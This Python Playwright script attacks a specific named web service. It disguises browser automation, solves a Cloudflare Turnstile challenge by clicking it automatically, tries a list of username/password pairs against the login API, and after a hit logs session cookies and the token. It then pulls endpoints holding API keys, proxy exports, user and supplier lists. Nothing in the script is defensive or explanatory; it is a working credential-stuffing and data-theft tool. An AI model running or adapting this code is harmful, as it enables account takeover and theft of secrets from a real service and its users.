import json, time, sys
from playwright.sync_api import sync_playwright

BASE = "https://k.hotkey.top"
SITEKEY = "0x4AAAAAAHK9qYR0do3aw5Db"
START = time.time()
def log(*a):
    print(*a, flush=True)

def main():
    try:
        cands = json.load(open("k0103_pairs.json"))
    except Exception:
        cands = [["admin", "123456"]]
    log("K0103 TURNSTILE START ts=%s cands=%d" % (time.strftime("%FT%TZ", time.gmtime()), len(cands)))
    with sync_playwright() as pw:
        browser = pw.chromium.launch(channel="chrome", headless=False,
            args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-blink-features=AutomationControlled", "--lang=zh-CN"])
        ctx = browser.new_context(locale="zh-CN", timezone_id="Asia/Shanghai", viewport={"width": 1366, "height": 900})
        ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined}); window.chrome=window.chrome||{runtime:{}};")
        page = ctx.new_page()
        page.on("console", lambda m: log("CONSOLE", m.type, (m.text or "")[:200]))
        def handler(route):
            try:
                u = route.request.url
                if "k.hotkey.top" in u and route.request.resource_type in ("script", "stylesheet", "image", "font", "media"):
                    route.abort()
                else:
                    route.continue_()
            except Exception:
                pass
        page.route("**/*", handler)
        try:
            page.goto(BASE + "/", wait_until="domcontentloaded", timeout=60000)
            log("GOTO_OK", page.url, (page.title() or "")[:80])
        except Exception as e:
            log("GOTO_ERR", repr(e)[:200])
        try:
            r = page.evaluate("""(sk) => new Promise((res) => {
                window.__t = ""; window.__err = "";
                function go() {
                    try {
                        const c = document.createElement("div");
                        c.id = "tsx";
                        c.style.cssText = "position:fixed;left:10px;top:10px;width:320px;height:90px;z-index:2147483647;background:#fff";
                        document.body.appendChild(c);
                        window.__wid = window.turnstile.render("#tsx", {sitekey: sk, action: "login", language: "zh-cn",
                            callback: (t) => { window.__t = String(t || ""); log_tok(t); },
                            "error-callback": (e) => { window.__err = String(e); },
                            "expired-callback": () => { window.__t = ""; }});
                        res("rendered");
                    } catch (e) { window.__err = "render:" + String(e); res("rendererr"); }
                }
                window.log_tok = (t) => { window.__t = String(t || ""); };
                const s = document.createElement("script");
                s.src = "https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit";
                s.onload = go;
                s.onerror = () => res("scriptfail");
                document.head.appendChild(s);
                setTimeout(() => res("script_timeout"), 30000);
            })""", SITEKEY)
            log("RENDER", r)
        except Exception as e:
            log("RENDER_ERR", repr(e)[:200])

        def wait_token(max_wait, do_click=True):
            t0 = time.time()
            clicked = False
            last = 0
            while time.time() - t0 < max_wait:
                tok = ""
                try:
                    tok = page.evaluate("() => window.__t || ''") or ""
                except Exception:
                    tok = ""
                if tok:
                    return tok, time.time() - t0
                el = time.time() - t0
                if el - last >= 8:
                    last = el
                    err = ""
                    try:
                        err = page.evaluate("() => window.__err || ''") or ""
                    except Exception:
                        pass
                    log("WAIT", "%.0f" % el, "tok_len=0", "err=" + err)
                    for f in page.frames:
                        if "challenges.cloudflare.com" in (f.url or ""):
                            try:
                                txt = f.locator("body").inner_text(timeout=800).strip().replace("\n", " ")[:120]
                                log("FRAME", f.url[:90], "|", txt)
                            except Exception:
                                pass
                if do_click and not clicked and el > 6:
                    clicked = True
                    for f in page.frames:
                        if "challenges.cloudflare.com" in (f.url or ""):
                            try:
                                n = f.locator("input[type=checkbox]").count()
                                log("CBF", f.url[:70], "checkboxes", n)
                                if n:
                                    f.locator("input[type=checkbox]").first.click(timeout=1500)
                                    log("CLICKED_CB")
                                else:
                                    b = f.locator("body")
                                    b.click(timeout=1500, force=True)
                                    log("CLICKED_BODY")
                            except Exception as e:
                                log("CLICKERR", repr(e)[:160])
                time.sleep(0.4)
            return "", time.time() - t0

        tok, el = wait_token(100)
        log("TOKEN1 len=%d t=%.0f %s" % (len(tok), el, tok[:24]))
        if not tok:
            try:
                page.screenshot(path="k0103_shot.png")
            except Exception:
                pass
            log("NO_TOKEN_END")
            browser.close()
            return

        def dump(tokv):
            eps = ["/api/auth/me", "/api/settings/api-keys", "/api/account/api-keys", "/api/auto-ops/deepseek",
                   "/api/settings/oss-storage", "/api/settings/vk-settlement-push", "/api/settings/notifications",
                   "/api/settings/proxies/export", "/api/users", "/api/suppliers", "/api/keys", "/api/stations",
                   "/api/customers", "/api/auto-ops/overview", "/api/announcements/latest", "/openapi/v1/key-types"]
            for ep in eps:
                try:
                    r = page.evaluate("""async ([p, t]) => {
                        try {
                            const r = await fetch(p, {headers: {Authorization: 'Bearer ' + t}});
                            const b = await r.text();
                            return {s: r.status, b: b.slice(0, 4000)};
                        } catch (e) { return {s: -1, b: String(e)}; }
                    }""", [ep, tokv])
                    log("@@", ep, "->", r.get("s"), (r.get("b") or "").replace("\n", " ")[:3000])
                except Exception as e:
                    log("@@ERR", ep, repr(e)[:120])
                time.sleep(1.5)

        solved = False
        for idx, cand in enumerate(cands):
            u, p = cand[0], cand[1]
            if tok:
                try:
                    res = page.evaluate("""async ([u, p, t]) => {
                        try {
                            const r = await fetch('/api/auth/login', {method: 'POST', headers: {'Content-Type': 'application/json'},
                                body: JSON.stringify({username: u, password: p, turnstile_token: t})});
                            const b = await r.text();
                            return {s: r.status, b: b.slice(0, 2000)};
                        } catch (e) { return {s: -1, b: String(e)}; }
                    }""", [u, p, tok])
                except Exception as e:
                    res = {"s": -2, "b": repr(e)[:200]}
                log("LOGIN", idx, u, p, "tok_len=%d" % len(tok), "->", res.get("s"), (res.get("b") or "")[:500])
                if res.get("s") == 200:
                    try:
                        j = json.loads(res.get("b"))
                        jtok = j.get("token") or j.get("access_token") or (j.get("data") or {}).get("token")
                    except Exception:
                        jtok = None
                    log("WIN_LOGIN", u, p, "jwttok_len=%d" % (len(jtok or "")))
                    try:
                        log("COOKIES", json.dumps(ctx.cookies())[:1500])
                    except Exception:
                        pass
                    if jtok:
                        dump(jtok)
                    solved = True
                    break
                if res.get("s") == 429:
                    log("LOCKED_429")
                    break
                # reset widget for a fresh token
                try:
                    page.evaluate("() => { window.__t=''; if (window.__wid !== undefined && window.turnstile) { try { window.turnstile.reset(window.__wid); } catch(e){} } }")
                except Exception:
                    pass
                tok, el2 = wait_token(70)
                log("TOKEN_NEXT len=%d t=%.0f" % (len(tok), el2))
        log("DONE solved=%s elapsed=%.0f" % (solved, time.time() - START))
        browser.close()

try:
    main()
except Exception as e:
    log("FATAL", repr(e)[:400])
